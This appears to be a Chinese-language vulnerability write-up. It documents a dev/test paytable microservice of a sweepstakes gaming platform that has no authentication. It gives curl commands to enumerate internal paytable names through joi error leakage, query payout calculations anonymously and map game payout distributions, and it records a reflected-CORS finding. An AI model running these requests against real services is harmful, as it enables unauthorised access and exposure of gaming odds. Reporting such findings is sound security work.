# Sweeps paytable dev/test 微服务未鉴权（枚举 + 派彩计算）

## 结论
`paytable.<env>.sweeps.<brand>.com`（Node.js/Express + joi）在 dev / test 环境**没有挂认证中间件**，
全部 4 条路由匿名可访问：

| 路由 | 方法 | 匿名结果 |
|---|---|---|
| `/paytableNames` | GET | 200，返回启用中的 paytable 列表 |
| `/betResult` | GET | 200，返回派彩计算结果 + sweepstakeReceipt |
| `/testBetResult` | GET | 200，不校验投注档位，直接返回派彩 |
| `/health` | GET | 200 "OK" |

同一份 `paytableNames` 数据在同平台主 API `api.<env>.sweeps.<brand>.com/paytables/paytableNames` 上返回
`401 {"message":"invalid access token"}` —— 差分成因是该平行微服务漏挂认证中间件，而非数据本身公开。

## 前置
- 无需任何账号 / token / Cookie（全匿名）。
- 仅 dev / test 环境，生产面不通（`api.production` 无对应公开入口）。
- 执行机有系统代理时必须 `curl --noproxy '*'`，否则代理回包污染判定。

## ① 定性：启用中的 paytable 列表
```bash
curl -sk --noproxy '*' -D - 'https://paytable.<env>.sweeps.<brand>.com/paytableNames'
```
判据：`HTTP/2 200`、`content-type: application/json`、`x-powered-by: Express`、
body `{"paytableNames":[...]}`（实测 dev 28 项）；ETag 形如 `W/"230-..."`，dev 与 test 逐字节相同可作旁证。

## ② 全量白名单：借 joi 校验错误回显
随便传一个非法 paytableName，joi 的 `isIn` 约束会把整个合法值集合写进错误信息：
```bash
curl -sk --noproxy '*' -o zzz.json -w 'HTTP %{http_code} %{size_download}B\n' \
  'https://paytable.<env>.sweeps.<brand>.com/betResult?paytableName=ZZZ'
```
响应：`400`、约 3714B：
```json
{"message":[{"target":{"paytableName":"ZZZ"},"value":"ZZZ","property":"paytableName",
  "children":[],"constraints":{"isIn":"paytableName must be one of the following values: ACES_HIGH, ALABAMA_7S, ARROW_BALANCED_1, ... VIKINGS_FREEGAMES"}}]}
```
提取全量表名（实测 159 个，含 `RESKIN_*` / `NGIG_*` / `ARROW_*` / `PADDYS_*` 等 reskin、实验、freegame 内部表）：
```bash
curl -s 'https://paytable.<env>.sweeps.<brand>.com/betResult?paytableName=ZZZ' \
 | python3 -c "import sys,json;print('\n'.join(json.load(sys.stdin)['message'][0]['constraints']['isIn'].split('values: ')[1].split(', ')))" > paytables.txt
```

## ③ 派彩计算
```bash
curl -sk --noproxy '*' \
  'https://paytable.<env>.sweeps.<brand>.com/betResult?paytableName=ACES_HIGH&betAmount=100&currency=SWEEP_TICKETS'
```
响应：
```json
{"result":{"amountWon":0},
 "sweepstakeReceipt":{"startDate":"2026-11-09T00:00:00.000Z",
                      "endDate":"2026-11-14T00:00:00.000Z","currentPosition":0}}
```
- 单次结果是随机的：`amountWon` 可能为 0；重复请求可命中 freegame 分支，返回
  `credits:[{"paytableNames":["<X>_FREEGAMES"],"creditsValue":N,...}]`。
- `sweepstakeReceipt` 直接暴露 sweepstakes 周期起止与当前进度（运营节奏）。

## ④ 直接观察游戏数学（test 端点）
```bash
curl -sk --noproxy '*' \
  'https://paytable.test.sweeps.<brand>.com/testBetResult?paytableName=PIRATES&betAmount=1&currency=POINTS'
# → {"result":{"amountWon":1.4000000000000001}}
```
`/testBetResult` 不校验投注档位白名单，可以任意 `betAmount` 扫描，是还原 paytable 赔付分布最省事的入口。

## 对照（必须做，用于把「公开数据」排除掉）
```bash
curl -sk --noproxy '*' -o /dev/null -w '%{http_code}\n' \
  'https://api.<env>.sweeps.<brand>.com/paytables/paytableNames'
# → 401 {"message":"invalid access token"}
```

## 附带发现：CORS 反射 + credentials
带任意 Origin 时 paytable 路由回显：
```
access-control-allow-origin: https://evil.example.com
access-control-allow-credentials: true
```
`OPTIONS` → `204`，`access-control-allow-methods: GET,HEAD,PUT,PATCH,POST,DELETE`。
由于这些路由本身免认证，CORS 缺陷不额外提权，但说明该服务使用默认宽松 CORS 中间件。

## 写面 / 注入面（已证否，别重复试）
- `POST/PUT/PATCH/DELETE` 对 4 条路由均 `404 Method not found`。
- 未知 query 参数被 joi whitelist 拒绝，无参数注入 / SSRF 入口。
- 结论：这是一个纯只读的数学计算微服务，攻击面就是「读 + 枚举」。

## 判断顺序小结
1. `/paytableNames` 200 且 Express 头 ⇒ 未鉴权成立。
2. `betResult?paytableName=ZZZ` 400 + joi `isIn` ⇒ 拿到全量内部表名。
3. 主 API 同路径 401 ⇒ 证明是漏挂认证，可定性为认证边界绕过。
4. 若目标只有 production 面 / 主 API 401 ⇒ 该微服务不可达，直接放弃。
